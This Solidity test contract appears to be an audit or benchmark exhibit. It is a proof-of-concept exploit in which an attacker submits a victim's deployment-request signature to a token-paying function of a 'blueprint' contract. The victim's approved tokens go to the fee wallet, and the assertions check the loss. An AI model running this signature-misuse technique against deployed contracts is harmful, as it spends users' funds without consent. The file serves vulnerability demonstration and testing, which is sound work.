// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L06b1_r2 is ExhibitHarness {
    uint256 constant COST = 100e18;
    uint256 constant FUND = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss_amount", COST);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, FUND);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);
        uint256 beforeFee = mockToken.balanceOf(feeWallet);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );

        assertEq(mockToken.balanceOf(victim), beforeBal - COST, "victim did not lose cost");
        assertEq(mockToken.balanceOf(feeWallet), beforeFee + COST, "fee wallet did not receive cost");
        assertEq(mockToken.balanceOf(attacker), 0, "attacker should not gain");
    }
}
